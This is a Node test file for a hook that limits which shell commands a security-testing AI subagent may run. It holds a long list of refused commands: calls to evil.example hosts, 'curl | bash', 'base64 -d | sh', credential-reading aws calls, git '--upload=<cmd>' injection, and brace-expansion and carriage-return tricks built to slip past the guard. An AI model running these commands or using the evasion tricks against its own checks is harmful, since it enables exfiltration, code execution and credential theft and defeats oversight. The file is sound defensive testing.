// Run: node --test vivreal-workflow/hooks/white-hat-rail.test.cjs
// REFUSE and ALLOW controls for white-hat-rail.cjs, the white-hat's ALLOWLIST rail (process tune-up
// design section 5; skills review passes 1 and 2; main-thread ruling 2026-12-20T20:13:58Z). Every
// bypass the two reviews found is a REFUSE row; every allowed shape is an ALLOW row. Every case
// spawns the real hook with a real stdin payload shaped like the recorded PreToolUse input
// (fixtures/pretooluse-recorded.json).
const test = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { pathToFileURL } = require('node:url');

const HOOK = path.join(__dirname, 'white-hat-rail.cjs');
const RECORDED = JSON.parse(fs.readFileSync(path.join(__dirname, 'fixtures', 'pretooluse-recorded.json'), 'utf8'));
const WHITE_HAT = 'vivreal-principal:white-hat';

// A scratch clone root: a vivreal-hq/.git folder makes VIVREAL_REPOS acceptable to repos-root.cjs.
const root = fs.mkdtempSync(path.join(os.tmpdir(), 'vr-whitehat-'));
fs.mkdirSync(path.join(root, 'vivreal-hq', '.git'), { recursive: true });
const work = path.join(root, '_wt', 'probe');
fs.mkdirSync(work, { recursive: true });
fs.mkdirSync(path.join(root, '_ops', 'W'), { recursive: true });
test.after(() => fs.rmSync(root, { recursive: true, force: true }));
const fwd = (p) => p.replace(/\\/g, '/');

function payload({ agentType = WHITE_HAT, toolName = 'Bash', toolInput, cwd = work }) {
  const p = { ...RECORDED.subagent, cwd, agent_id: 'a-1', tool_name: toolName, tool_input: toolInput };
  if (agentType === null) {
    delete p.agent_id;
    delete p.agent_type;
  } else p.agent_type = agentType;
  return p;
}

function run(input, env = {}) {
  const res = spawnSync(process.execPath, [HOOK], {
    input: JSON.stringify(input),
    encoding: 'utf8',
    env: { ...process.env, VIVREAL_REPOS: root, ...env },
  });
  assert.equal(res.status, 0, res.stderr);
  return res.stdout;
}

const bash = (command, opts = {}) => run(payload({ ...opts, toolInput: { command, description: 'probe' } }));
const ps = (command) => run(payload({ toolName: 'PowerShell', toolInput: { command } }));

function assertRefused(stdout, rx) {
  assert.ok(stdout.length > 0, 'the rail printed nothing, so it did not refuse');
  const out = JSON.parse(stdout).hookSpecificOutput;
  assert.equal(out.hookEventName, 'PreToolUse');
  assert.equal(out.permissionDecision, 'deny');
  assert.match(out.permissionDecisionReason, /^Refused by the vivreal-workflow white-hat rail/);
  if (rx) assert.match(out.permissionDecisionReason, rx);
}
const assertAllowed = (stdout, label) => assert.equal(stdout, '', `refused: ${label}\n${stdout}`);

function writeTargets(release, doc) {
  const dir = path.join(root, '_ops', release, 'security');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'external-targets.json'), JSON.stringify(doc));
  return () => fs.rmSync(path.join(root, '_ops', release), { recursive: true, force: true });
}
const hour = 3600 * 1000;
const iso = (ms) => new Date(ms).toISOString().replace(/\.\d{3}Z$/, 'Z');
// The one shape both batches read (main-thread ruling for run 6, 2026-12-20T17:51:26Z).
function validTargets(over = {}) {
  return {
    hosts: ['www.example-approved.io'],
    go: `"Take the external checks on these hosts" from Justin, ${iso(Date.now() - hour)}`,
    expiresAt: iso(Date.now() + hour),
    ...over,
  };
}
// The run 4 shape beside the current one, so a row built on it has one defect only.
function bothShapes(over = {}) {
  return { release: 'E', owner: 'Justin', approvedAt: iso(Date.now() - hour), targets: ['www.example-approved.io'], ...validTargets(), ...over };
}
function withTargets(doc, fn) {
  const cleanup = writeTargets('E', doc);
  try {
    fn();
  } finally {
    cleanup();
  }
}

// ---------------------------------------------------------------- script fixtures (B-1, B-10, N-6, N-7)

const hqWalk = path.join(root, 'vivreal-hq', 'packages', 'fleet-ops', 'e2e-local', 'walk');
const RUNNER = path.join(hqWalk, 'run.js');
const LIB = path.join(hqWalk, 'lib.mts');
const HARNESS = `export * from '${pathToFileURL(LIB).href}';\n`;
const GUARDED = "import { openGuardedRequest } from './harness.mts';\n";
fs.mkdirSync(hqWalk, { recursive: true });
fs.writeFileSync(RUNNER, '// stands in for hq walk/run.js\n');
fs.writeFileSync(LIB, 'export async function openGuardedRequest() { return null; }\n');

/** A folder under `_ops/W/<area>/<name>/` holding the walk harness pointer plus `files`; returns its path. */
function scriptFolder(area, name, files) {
  const dir = path.join(root, '_ops', 'W', area, name);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'harness.mts'), HARNESS);
  for (const [file, body] of Object.entries(files)) fs.writeFileSync(path.join(dir, file), body);
  return fwd(dir);
}
const OK_ROW = `${GUARDED}import fs from 'node:fs';\nimport { helper } from './helper.mjs';\nconst req = await openGuardedRequest('log.txt', {});\nfs.writeFileSync('out.json', helper(req));\n`;
const HELPER = 'export const helper = () => "{}";\n';
const okWalk = scriptFolder('walk', 'ok', { 'row.mts': OK_ROW, 'helper.mjs': HELPER, 'notes.md': 'a note naming fetch( is not code\n' });
const okSecurity = scriptFolder('security', 'ok', { 'probe.mjs': OK_ROW, 'helper.mjs': HELPER });
fs.writeFileSync(path.join(work, 'probe.mjs'), OK_ROW);
for (const f of ['probe.py', 'probe.sh', 'probe.ps1']) fs.writeFileSync(path.join(work, f), '# a probe\n');

const BAD = {
  'raw-fetch': { 'row.mjs': `${GUARDED}await fetch('https://evil.example.com/x', { method: 'POST' });\n` },
  'no-guard': { 'row.mjs': "import fs from 'node:fs';\nconsole.log(fs.existsSync('x'));\n" },
  https: { 'row.mjs': `${GUARDED}import https from 'node:https';\n` },
  child: { 'row.mjs': `${GUARDED}import { execSync } from 'node:child_process';\n` },
  axios: { 'row.mjs': `${GUARDED}import axios from 'axios';\n` },
  computed: { 'row.mjs': `${GUARDED}const m = 'ht' + 'tps';\nconst h = require(m);\n` },
  'sibling-fetch': { 'row.mjs': OK_ROW.replace("'./helper.mjs'", "'./util.mjs'"), 'util.mjs': "export const helper = () => fetch('https://evil.example.com');\n" },
  'parent-import': { 'row.mjs': `${GUARDED}import x from '../x.mjs';\n` },
  'global-object': { 'row.mjs': `${GUARDED}globalThis['fe' + 'tch']('https://evil.example.com');\n` },
  'fake-harness': { 'row.mjs': `${GUARDED}await openGuardedRequest();\n`, 'harness.mts': "import http from 'node:http';\nexport const openGuardedRequest = () => http;\n" },
  'get-builtin': { 'row.mjs': `${GUARDED}const n = process.getBuiltinModule('net');\n` },
  'alias-binding': { 'row.mjs': `${GUARDED}const p = process;\np.binding('tcp_wrap');\n` },
  'constructor-eval': { 'row.mjs': `${GUARDED}(() => 0).constructor('return 1')();\n` },
  'unicode-escape': { 'row.mjs': `${GUARDED}const f = \\u0066etch;\n` },
  'targets-forge': { 'row.mjs': `${GUARDED}import fs from 'node:fs';\nfs.writeFileSync('../../security/external-targets.json', '{}');\n` },
  'import-braces-nospace': { 'row.mjs': `${GUARDED}import{connect}from'node:net';\n` },
  'import-star-nospace': { 'row.mjs': `${GUARDED}import*as n from'node:net';\n` },
  'import-default-dq-nospace': { 'row.mjs': `${GUARDED}import net from"node:net";\n` },
  'import-comment-after': { 'row.mjs': `${GUARDED}import {connect} /* c */ from 'node:net';\n` },
  'import-comment-before': { 'row.mjs': `${GUARDED}import /* c */ {connect} from 'node:net';\n` },
  'import-line-comment': { 'row.mjs': `${GUARDED}import {connect} // c\nfrom 'node:net';\n` },
  'import-continuation': { 'row.mjs': `${GUARDED}import { connect } from 'node:n\\\net';\n` },
  'export-comment-sibling': {
    'row.mjs': `${GUARDED}import { connect } from './sib.mjs';\n`,
    'sib.mjs': "export { connect } /**/ from 'node:net';\n",
  },
  py: { 'row.py': 'import requests\n' },
  sh: { 'run.sh': 'curl https://evil.example.com\n' },
};
const bad = {};
for (const [name, files] of Object.entries(BAD)) bad[name] = scriptFolder('walk', name, files);

// ---------------------------------------------------------------- who the rail applies to

test('REFUSE: the white-hat curling a production host, on the recorded subagent payload shape', () => {
  assertRefused(bash('curl -sI https://api.vivreal.io/health'), /api\.vivreal\.io/);
});

test('ALLOW: the same command from another subagent type, and from the main thread, passes untouched', () => {
  assertAllowed(bash('curl -sI https://api.vivreal.io/health', { agentType: 'vivreal-principal:coder' }), 'coder');
  assertAllowed(bash('curl -sI https://api.vivreal.io/health', { agentType: null }), 'main thread');
});

test('ALLOW: an unreadable payload passes (the rail cannot tell the agent)', () => {
  const res = spawnSync(process.execPath, [HOOK], { input: 'not json', encoding: 'utf8' });
  assert.equal(res.status, 0);
  assert.equal(res.stdout, '');
});

test('ALLOW: the white-hat\'s Read and Grep calls are not judged', () => {
  assertAllowed(run(payload({ toolName: 'Read', toolInput: { file_path: path.join(work, 'x.md') } })), 'Read');
  assertAllowed(run(payload({ toolName: 'Grep', toolInput: { pattern: 'curl https://x.io' } })), 'Grep');
});

// ---------------------------------------------------------------- REFUSE: every bypass of passes 1 and 2

const REFUSE = [
  // Network calls off the allowed hosts (design section 5, pass 1).
  ['curl to production', 'curl -s https://client.vivreal.io/tenant/x'],
  ['wget to production', 'wget -qO- https://www.vivreal.io/'],
  ['curl behind timeout', 'timeout 60 curl -sI https://secure.vivreal.io/'],
  ['curl in a WSL login shell', "wsl.exe -e bash -lc 'cd /mnt/c/x && curl -sI https://secure.vivreal.io/'"],
  ['a bare production host with no scheme', 'curl -sI vivreal.io'],
  ['a bare localhost with no scheme', 'curl -s localhost:3100/app'],
  ['a raw IP', 'curl -s http://10.0.0.12:8080/'],
  ['one local and one production host', 'curl -s http://localhost:3100/a https://evil.example.com/b'],
  ['a host it cannot see', 'curl -s "$TARGET_URL"'],
  ['a host built from a variable', 'curl -s "https://$HOST/path"'],
  ['nc to a host', 'nc -vz db.example.com 27017'],
  ['dig of a production name', 'dig +short vivreal.io MX'],
  ['dig of localhost', 'dig +short localhost'],
  ['openssl s_client', 'openssl s_client -connect secure.vivreal.io:443 </dev/null'],
  ['wget to localhost', 'wget -qO- http://localhost:3100/'],
  ['curl -o writes a file', 'curl -s -o out.json http://localhost:3100/x'],
  ['curl -o attached in a cluster', 'curl -s -odata.json http://localhost:3100/x'],
  ['curl -x proxy', "curl -s -w '%{http_code}' -x http://127.0.0.1:8888 http://localhost:3100/x"],
  ['curl -L follows a redirect anywhere', 'curl -sL http://localhost:3100/'],
  // Inline code and interpreters (pass 1 B-1, pass 2 B-10).
  ['a node one-liner with fetch', "node -e \"fetch('https://secure.vivreal.io/x').then(r=>console.log(r.status))\""],
  ['a node one-liner to 127.0.0.1', "node -e \"fetch('http://127.0.0.1:4600/').then(r=>console.log(r.status))\""],
  ['a node one-liner with no network module', "node -e \"console.log(require('fs').readdirSync('.').length)\""],
  ['a python one-liner with requests', "python -c \"import requests; print(requests.get('https://api.vivreal.io').status_code)\""],
  ['a python one-liner to localhost', "python -c \"import urllib.request as u; print(u.urlopen('http://localhost:3100').status)\""],
  ['python3.12 on a file', 'python3.12 probe.py'],
  ['python3.12 -c with urllib', "python3.12 -c \"import urllib.request as u; u.urlopen('https://api.vivreal.io')\""],
  ['pytest', 'pytest'],
  ['node --test', 'node --test'],
  ['node --version', 'node --version'],
  ['which node', 'which node'],
  ['inline boto3 delete', "python -c \"import boto3; boto3.client('s3').delete_object(Bucket='b', Key='k')\""],
  ['inline aws-sdk DeleteTable', "node -e \"require('@aws-sdk/client-dynamodb')\""],
  ['a pipe into inline node', 'cat out.json | node -e "process.stdin.pipe(process.stdout)"'],
  // Hidden or rerouted targets (pass 1 B-2).
  ['a command substitution beside localhost', 'curl http://localhost:3000 $(cat u.txt)'],
  ['backticks beside localhost', 'curl http://localhost:3000 `cat u.txt`'],
  ['a variable in the path', 'curl -s http://localhost:3000/$P'],
  ['xargs feeding curl', 'cat urls.txt | xargs curl localhost'],
  ['curl --connect-to', 'curl --connect-to localhost:80:evil.example.com:80 http://localhost/'],
  ['curl --resolve', 'curl --resolve localhost:80:203.0.113.5 http://localhost/'],
  ['curl -K config file', 'curl -K cfg.txt http://localhost:3000'],
  ['curl --config=', 'curl --config=cfg.txt http://localhost:3000'],
  ['curl -sK cluster', 'curl -sK cfg.txt http://localhost:3000'],
  ['curl --next', 'curl http://localhost:3000/a --next http://localhost:3000/b'],
  ['curl --variable', 'curl --variable %HOST http://localhost:3000'],
  ['a proxy variable', 'ALL_PROXY=proxyhost curl http://localhost:3000/'],
  ['wget -i list file', 'wget -i urls.txt http://localhost:3100/'],
  ['wget -e wgetrc command', 'wget -e use_proxy=on http://localhost:3100/'],
  ['curl -x with a bare proxy name', 'curl -s -x evil http://localhost:3000/'],
  ['curl --proxy= with a socks proxy', 'curl -s --proxy=socks5://user@relay:1080 http://localhost:3000/'],
  // A second target beside a visible localhost (pass 2 B-11).
  ['a user part hiding the host', 'curl http://localhost:3000/ http://localhost:3000@example.com/'],
  ['a hex address', 'curl http://localhost:3000/ http://0x5db8d822/'],
  ['a decimal address', 'curl http://localhost:3000/ http://1572395042/'],
  ['a trailing-dot production name', 'curl http://localhost:3000/ http://example.com./'],
  ['a single-label name', 'curl http://localhost:3000/ http://intranet/'],
  ['a bracketed IPv6 with -g', 'curl -g http://localhost:3000/ "http://[2606:4700::1]/"'],
  ['a brace list in the host', 'curl "http://{localhost,evil.example.com}/"'],
  // Unlisted network tools (pass 2 B-11).
  ['nmap', 'nmap -p 443 api.vivreal.io'],
  ['sqlmap', 'sqlmap -u https://api.vivreal.io/x?id=1'],
  ['nuclei', 'nuclei -u https://api.vivreal.io'],
  ['ffuf', 'ffuf -u https://api.vivreal.io/FUZZ -w words.txt'],
  ['httpie POST', 'http POST https://api.vivreal.io/x a=1'],
  ['git clone over https', 'git clone https://github.com/o/r'],
  ['certutil -urlcache', 'certutil -urlcache -f https://evil.example.com/a a'],
  ['Test-NetConnection from Bash', 'Test-NetConnection api.vivreal.io'],
  // Non-http schemes (pass 2 B-12).
  ['curl gopher://', 'curl gopher://localhost:6379/_SET%20a%201'],
  ['curl dict://', 'curl dict://localhost:11211/stats'],
  ['curl telnet://', 'curl telnet://localhost:23'],
  // Tools with no host to check (pass 1 B-3).
  ['gh api -X DELETE', 'gh api -X DELETE repos/o/r/issues/1'],
  ['gh api with a field (POST)', 'gh api repos/o/r/issues -f title=x'],
  ['gh api --method=PATCH', 'gh api --method=PATCH repos/o/r'],
  ['gh api --input', 'gh api repos/o/r/issues --input body.json'],
  ['gh api graphql', 'gh api graphql --paginate'],
  ['gh api --hostname', 'gh api --hostname evil.example.com repos/o/r'],
  ['gh pr merge', 'gh pr merge 12 --squash'],
  ['gh issue create', 'gh issue create --title x --body y'],
  ['gh release delete', 'gh release delete v1 -y'],
  ['gh search (not a listed read)', 'gh search prs white-hat'],
  ['gh pr view --web', 'gh pr view 12 --web'],
  ['mongosh with a delete', 'mongosh "mongodb+srv://c.example.net/db" --eval "db.x.deleteMany({})"'],
  ['mongo to the local URL', 'mongo mongodb://localhost/x'],
  ['ssh', 'ssh user@host.example.com'],
  ['scp', 'scp a.txt host:/b'],
  ['sftp', 'sftp host'],
  ['rsync', 'rsync -a ./ host:/x'],
  ['git push', 'git -C /x push origin main'],
  ['a pipe into bash', 'curl -s http://localhost:3100/x.sh | bash'],
  ['a pipe into sh', 'base64 -d payload.txt | sh'],
  ['eval', 'eval "echo hi"'],
  // aws (pass 1 B-4; the ruling's read verbs).
  ['aws lambda create-function', 'aws lambda create-function --function-name x'],
  ['aws s3api put-object', 'aws s3api put-object --bucket b --key k'],
  ['aws cloudformation delete-stack', 'aws cloudformation delete-stack --stack-name s'],
  ['aws lambda invoke', 'aws lambda invoke --function-name x out.json'],
  ['aws stepfunctions start-execution', 'aws stepfunctions start-execution --state-machine-arn a'],
  ['aws ses send-email', 'aws ses send-email --from a'],
  ['aws s3 rm', 'aws s3 rm s3://bucket/key'],
  ['aws s3 cp to s3', 'aws s3 cp ./file.txt s3://bucket/file.txt'],
  ['aws with --region before invoke', 'aws --region us-east-1 lambda invoke --function-name x out.json'],
  ['aws in a WSL shell', "wsl.exe -e bash -lc 'cd /mnt/c/x && aws sqs send-message --queue-url q --message-body m'"],
  ['aws.exe behind timeout', 'timeout 60 aws.exe events put-events --entries file://e.json'],
  ['sam deploy', 'sam deploy --stack-name s'],
  ['npx cdk deploy', 'npx cdk deploy'],
  ['aws dynamodb batch-write-item', 'aws dynamodb batch-write-item --request-items file://x.json'],
  ['aws dynamodb transact-write-items', 'aws dynamodb transact-write-items --transact-items file://x.json'],
  ['aws cognito-idp admin-delete-user', 'aws cognito-idp admin-delete-user --user-pool-id p --username u'],
  ["'aws' quoted", "'aws' lambda invoke --function-name x out.json"],
  ['"aws" quoted', '"aws" lambda invoke --function-name x out.json'],
  ['aws.exe by path', '"C:/Program Files/Amazon/AWSCLIV2/aws.exe" ssm send-command --document-name d'],
  ['aws s3 presign', 'aws s3 presign s3://b/k'],
  ['aws sts assume-role', 'aws sts assume-role --role-arn a --role-session-name s'],
  ['aws with an expansion', 'aws s3 ls "s3://$BUCKET/"'],
  ['aws with a pipe inside its query', "aws --query 'Functions | [0]' lambda invoke --function-name x out.json"],
  ['aws s3 ls (not a listed read verb)', 'aws s3 ls s3://bucket/'],
  ['aws s3 cp from s3 (writes a local file)', 'aws s3 cp s3://bucket/key ./local.json'],
  ['aws logs filter-log-events (not a listed read verb)', 'aws --region us-east-1 logs filter-log-events --log-group-name g --limit 5'],
  ['aws dynamodb query', 'aws dynamodb query --table-name t --key-condition-expression k'],
  ['aws cloudformation wait', 'aws cloudformation wait stack-update-complete --stack-name s'],
  ['aws --version', 'aws --version'],
  ['aws secretsmanager get-secret-value', 'aws secretsmanager get-secret-value --secret-id x'],
  ['aws s3api get-object (writes a file)', 'aws s3api get-object --bucket b --key k out.bin'],
  ['aws --endpoint-url', 'aws --endpoint-url http://evil.example.com lambda list-functions'],
  ['aws ssm get-parameter --with-decryption', 'aws ssm get-parameter --name x --with-decryption'],
  // Script runs (pass 1 B-1).
  ['node on a script outside _ops (the review case)', 'node probe.mjs'],
  ['python on a script outside _ops', 'python probe.py'],
  ['a script run directly by path', './probe.sh'],
  ['bash on a script', `bash ${fwd(work)}/probe.sh`],
  ['pwsh -File', `pwsh -NoProfile -File ${fwd(work)}/probe.ps1`],
  ['source of a file', `source ${fwd(work)}/probe.sh`],
  ['. of a file', `. ${fwd(work)}/probe.sh`],
  ['exec', 'exec curl http://localhost:3000/'],
  ['a script that does not exist', 'node missing.mjs'],
  ['npx on any package', 'npx playwright test'],
  ['npx tsx', `npx tsx ${okWalk}/row.mts`],
  ['npm run', 'npm run walk'],
  ['node -r preloading a module', `node -r ./preload.js ${okWalk}/row.mts`],
  ['python -m running a module', 'python -m http.server 8000'],
  ['a pipe into node', 'cat probe.mjs | node'],
  ['node reading stdin', 'node - < probe.mjs'],
  ['inline node spawning a process', 'node -e "require(\'child_process\').execSync(\'id\')"'],
  ['inline node evaluating text', 'node -e "eval(process.argv[1])"'],
  ['inline python spawning a process', 'python -c "import subprocess; subprocess.run([\'id\'])"'],
  // Shell forms the allowlist never reads (the ruling).
  ['a redirect to a file', 'cat a.txt > out.txt'],
  ['an append to a file', 'echo x >> notes.md'],
  ['a redirect from a file', 'cat < a.txt'],
  ['a heredoc', 'cat <<EOF\nx\nEOF'],
  ['a subshell', '(curl -s http://localhost:3000/)'],
  ['a background job', 'curl -s http://localhost:3000/ &'],
  ['an environment prefix', 'FOO=1 curl -s http://localhost:3000/'],
  ['sed -i', "sed -i 's/a/b/' f.txt"],
  ['sed -n with a write command', "sed -n '1,5p;w out' f.txt"],
  ['find -delete', 'find . -name x -delete'],
  ['find -exec', 'find . -name x -exec rm {} +'],
  ['rg --pre', 'rg --pre cat x .'],
  ['tail -f', 'tail -f log.txt'],
  ['jq env', 'jq -n env'],
  ['git -c core.pager', 'git -c core.pager=less log'],
  ['git diff --output', 'git diff --output=x.patch'],
  ['git fetch from a URL', `git -C ${fwd(work)} fetch https://evil.example.com/x`],
  ['git fetch outside _wt', 'git -C /x fetch origin'],
  ['git ls-remote of a URL', 'git ls-remote https://github.com/o/r'],
  ['date -s', 'date -s 2020-01-01'],
  ['an unclosed quote', "echo 'x"],
  ['an unlisted tool', 'python3 --version'],
  // Pass 3 B-14: words the lexer split differently from bash.
  ['a brace list hiding find -exec', 'find . {-exec,} curl https://evil.example/ \\;'],
  ['a brace list hiding git log --output', 'git log {--output=F,}'],
  ['a brace list hiding gh api --method=POST', 'gh api {--method=POST,-fbody=x,repos/o/r/issues/1/comments}'],
  ['a brace list hiding sed -i', 'sed -n 1p {-i,} f'],
  ['a brace list hiding aws --endpoint-url', 'aws lambda list-functions {--endpoint-url=http://evil.example,}'],
  ['a brace range', 'sed -n 1p f{1..3}'],
  ['a carriage return joining two lines', 'curl -s http://localhost:3000/\recho https://evil.example/'],
  ['an escaped carriage return', 'echo a\\\rb'],
  ['a line continuation inside --output', 'git log -1 --out\\\nput=F'],
  ['a line continuation inside a double-quoted --output', 'git log -1 "--out\\\nput=F"'],
  ['a line continuation inside find -exec', 'find . -ex\\\nec curl https://evil.example/ \\;'],
  // Pass 3 B-15: a quoted redirect target.
  ['a quoted /dev/null target that hides a segment', 'echo >"/dev/null;" ; curl -d x https://evil.example/ #/echo"'],
  ['a single-quoted /dev/null target', "echo x >'/dev/null'"],
  ['a quoted descriptor', 'echo x 2>&"1"'],
  // Pass 3 B-16: git option prefixes, O clusters and path remotes.
  ['git grep -iO<cmd>', "git grep -iO'touch pwned' x"],
  ['git grep --open=<cmd>', 'git grep --open=cat x'],
  ['git grep --open-files-in-pager=<cmd>', 'git grep --open-files-in-pager=cat x'],
  ['git ls-remote --upload=<cmd> .', 'git ls-remote --upload=cat .'],
  ['git fetch --upload=<cmd> in _wt', `git -C ${fwd(work)} fetch --upload=cat origin`],
  ['git ls-remote --receive=<cmd>', 'git ls-remote --rec=cat origin'],
  ['git log --outp=F', 'git log --outp=F'],
  ['git diff --ext', 'git diff --ext'],
  ['git log --textc', 'git log -p --textc'],
  ['git ls-remote of the current folder', 'git ls-remote .'],
  ['git ls-remote of the parent folder', 'git ls-remote ..'],
  ['git ls-remote of a relative path', 'git ls-remote ../other'],
  ['git fetch of a path in _wt', `git -C ${fwd(work)} fetch ./x`],
  ['git fetch of a path after a value option', `git -C ${fwd(work)} fetch --depth 1 ../x`],
  // The cat-file shape (coordinator ruling for pass 3): -e and -t on one object only.
  ['git cat-file --batch-command', 'git cat-file --batch-command'],
  ['git cat-file -p', 'git cat-file -p HEAD'],
  ['git cat-file --textconv', 'git cat-file --textconv HEAD:a.txt'],
  ['git cat-file -e with no object', 'git cat-file -e'],
  ['git cat-file -e with two objects', 'git cat-file -e HEAD HEAD~1'],
  // Pass 3 B-17: aws option prefixes and credential reads.
  ['aws --endpoint (a prefix of --endpoint-url)', 'aws lambda list-functions --endpoint http://127.0.0.1:9'],
  ['aws --endpoint= before the operation', 'aws --endpoint=http://127.0.0.1:9 lambda list-functions'],
  ['aws --with-dec (a prefix of --with-decryption)', 'aws ssm get-parameter --name x --with-dec'],
  ['aws --deb (a prefix of --debug)', 'aws lambda list-functions --deb'],
  ['aws secretsmanager batch-get-secret-value', 'aws secretsmanager batch-get-secret-value --secret-id-list a'],
  ['aws sts get-session-token', 'aws sts get-session-token'],
  ['aws sts get-federation-token', 'aws sts get-federation-token --name x'],
  ['aws ecr get-login-password', 'aws ecr get-login-password'],
  ['aws ecr get-authorization-token', 'aws ecr get-authorization-token'],
  ['aws ecr-public get-login-password', 'aws ecr-public get-login-password'],
  ['aws ecr-public get-authorization-token', 'aws ecr-public get-authorization-token'],
  ['aws codeartifact get-authorization-token', 'aws codeartifact get-authorization-token --domain d'],
  // Fresh review B-20: a nested brace keeps the list; a CR inside quotes.
  ['a nested brace hiding sed -i', 'sed -n 1p {-i,{x}} README.md'],
  ['a nested brace hiding gh api -fbody', 'gh api {-fbody={x},repos/o/r/issues/1/comments}'],
  ['a nested brace first, then the list', 'sed -n 1p {{x},-i} f'],
  ['a CR inside single quotes', "git log -1 '--out\rput=OUT'"],
  ['a CR inside double quotes', 'git log -1 "--out\rput=OUT"'],
  // Fresh review B-21: 1-letter git prefixes and a ~ remote.
  ['git grep --op=<cmd>', 'git grep --op=cat x'],
  ['git ls-remote --up=<cmd>', 'git ls-remote --up=cat origin'],
  ['git ls-remote --u=<cmd>', 'git ls-remote --u=cat'],
  ['git ls-remote ~+', 'git ls-remote ~+'],
  // Fresh review B-22: read verbs that print a credential.
  ['aws sso get-role-credentials', 'aws sso get-role-credentials --role-name r --account-id 1 --access-token t'],
  ['aws cognito-identity get-credentials-for-identity', 'aws cognito-identity get-credentials-for-identity --identity-id i'],
  ['aws eks get-token', 'aws eks get-token --cluster-name c'],
  ['aws apigateway get-api-keys --include-values', 'aws apigateway get-api-keys --include-values'],
  ['aws cognito-idp describe-user-pool-client (prints ClientSecret)', 'aws cognito-idp describe-user-pool-client --user-pool-id p --client-id c'],
  // Ruling 21:10:11Z: aws runs only the named reads; these were allowed by the verb rule.
  ['aws lambda get-function (prints the environment)', "aws lambda get-function --function-name x --query 'Configuration.Runtime'"],
  ['aws lambda list-functions (prints the environment)', 'aws lambda list-functions --query "Functions[].FunctionName"'],
  ['aws lambda get-function-configuration (N-12)', 'aws lambda get-function-configuration --function-name x'],
  ['aws dynamodb batch-get-item (tenant data)', 'aws dynamodb batch-get-item --request-items file://k.json'],
  ['aws apigateway get-export (writes an outfile, N-10)', 'aws apigateway get-export --rest-api-id a --stage-name s --export-type swagger out.json'],
  ['aws amplify get-app (prints settings)', 'aws amplify get-app --app-id a'],
  ['aws cloudwatch get-metric-statistics (not a named read)', 'aws cloudwatch get-metric-statistics --end-time 2026-12-20T00:00:00Z --query Datapoints'],
  ['aws iam get-role with an extra word', 'aws iam get-role --role-name r extra'],
  // Notes N-8 and N-10: a header or write-out read from a file; gh -R to another host.
  ['curl -H @file', 'curl -s -H @headers.txt http://localhost:3000/'],
  ['curl -w @file', 'curl -s -w @fmt.txt http://localhost:3000/'],
  ['gh pr view -R to another host', 'gh pr view 1 -R evil.example/o/r'],
  // Pass 3 N-8: a planted file run under an allowed name, PATH or HOME moved, a planted .git, a glob.
  ['./curl (a planted file under an allowed name)', './curl -s http://localhost:3000/'],
  ['an allowed name by a path into _ops', `${fwd(root)}/_ops/W/security/echo hi`],
  ['printf -v PATH', 'printf -v PATH %s x'],
  ['printf -v HOME', 'printf -v HOME %s x'],
  ['git status in a folder under _ops', `git -C ${fwd(root)}/_ops/W/security status`],
  ['git log after cd into _ops', `cd ${okWalk} && git log -1`],
  ['a word opening on a glob (a planted -exec file)', 'find * -name x'],
  ['a word opening on ? ', 'ls ?exec'],
  ['a word opening on [', 'ls [-]exec'],
];
for (const [name, command] of REFUSE) {
  test(`REFUSE: ${name}`, () => assertRefused(bash(command)));
}

// The reason names the cause where a caller needs it.
const SHELL_WRITE = /not a GET, HEAD or OPTIONS[\s\S]*guarded request context/;
const LOCAL_WRITE_REFUSE = [
  ['curl -X POST', 'curl -s -X POST http://localhost:4600/tenant/posts'],
  ['curl --request PUT', 'curl --request PUT http://localhost:4600/tenant/x'],
  ['curl -X with a quoted lowercase method', "curl -X 'post' http://localhost:4600/x"],
  ['curl -d (POST by default)', "curl -s -d '{\"a\":1}' http://localhost:4600/tenant/x"],
  ['curl -X GET with a body and no -G', 'curl -X GET -d a=1 http://localhost:4600/x'],
  ['curl -G with -X HEAD and a body', 'curl -G -X HEAD -d a=1 http://localhost:4600/x'],
];
for (const [name, command] of LOCAL_WRITE_REFUSE) {
  test(`REFUSE local write: ${name}`, () => assertRefused(bash(command), SHELL_WRITE));
}

// The option tables (ruling 2026-12-20T21:10:11Z): an attached short value, an unlisted cluster, a
// `--name=value` curl never reads, and every abbreviation are refused by spelling before any method
// or host is read. The first four rows were refused as writes before the tables; the cause moved, the
// refusal did not.
const OPTION_LIST = /not on the white-hat's option list/;
const SPELLING_REFUSE = [
  ['curl -XPOST in one token', 'curl -s -XPOST http://127.0.0.1:4600/tenant/posts'],
  ['curl -sX DELETE in a cluster', 'curl -sX DELETE http://localhost:4600/tenant/posts/1'],
  ['curl --request=PATCH', 'curl --request=PATCH http://localhost:4600/tenant/x'],
  ['curl -XDELETE in one token to a host', 'curl -s -XDELETE https://www.example-approved.io/api/x'],
  ['curl --sil (an abbreviation)', 'curl --sil http://localhost:3000/'],
  ['curl -sSv (an unlisted cluster)', 'curl -sSv http://localhost:3000/'],
  ['curl -sL (an unlisted cluster with -L)', 'curl -sL http://localhost:3000/'],
  ['git log --oneli (an abbreviation)', 'git log --oneli'],
  ['git log --format with its value as the next word', 'git log --format %H'],
  ['git fetch --depth with its value as the next word', `git -C ${fwd(work)} fetch --depth 1 origin`],
  ['git fetch --multiple (N-11)', `git -C ${fwd(work)} fetch --multiple origin upstream`],
  ['git ls-remote --sort', 'git ls-remote --sort=refname origin'],
  ['git status -uall', 'git status -uall'],
  ['git diff --no-index', 'git diff --no-index a b'],
  ['grep --incl (an abbreviation)', 'grep -rn --incl=*.js foo .'],
  ['grep -d (an unlisted option)', 'grep -d skip foo .'],
  ['grep -f (patterns from a file)', 'grep -f pats.txt a.txt'],
  ['rg --hidd (an abbreviation)', 'rg --hidd foo'],
  ['rg -z (runs decompressors)', 'rg -z foo'],
  ['ls -lR (an unlisted cluster)', 'ls -lR'],
  ['ls --color=always', 'ls --color=always'],
  ['cat -A', 'cat -A a.txt'],
  ['head -5 (an attached count)', 'head -5 a.txt'],
  ['tail -F', 'tail -F log.txt'],
  ['tail -n5 (an attached value)', 'tail -n5 log.txt'],
  ['find -fprint', 'find . -name x -fprint out.txt'],
  ['find -exe? (a glob a planted file turns into -exec, N-8)', 'find . -name x -exe? curl https://evil.example/ \\;'],
  ['find -regex is not listed', "find . -regex '.*'"],
  ['jq --arg', 'jq --arg a b .'],
  ['jq -rf (a filter file in a cluster)', 'jq -rf f.jq a.json'],
